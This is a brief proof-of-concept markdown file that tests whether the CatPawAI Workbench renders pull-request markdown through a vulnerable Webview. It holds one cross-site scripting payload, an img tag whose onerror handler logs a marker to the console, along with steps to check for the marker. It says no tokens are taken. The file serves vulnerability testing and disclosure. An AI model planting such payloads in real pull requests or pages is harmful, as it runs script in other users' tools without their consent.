# CatPawAI PR render PoC

This file is a harmless marker for a CatPawAI PR rendering test.

Use the PR description or a PR comment to verify whether CatPawAI Workbench renders remote PR markdown through the vulnerable Webview path.

Minimal console-only payload:

```html
<p>p</p><img src="http://127.0.0.1:65535/catpaw-pr-xss-poc.png" onerror="console.log('catpaw_pr_xss_poc_'+Date.now())">
```

Expected proof:

- Open this PR in CatPawAI Workbench.
- Open Webview Developer Tools.
- Check whether the Console prints `catpaw_pr_xss_poc_<timestamp>`.

No token exfiltration or state-changing bridge methods are used in this PoC.
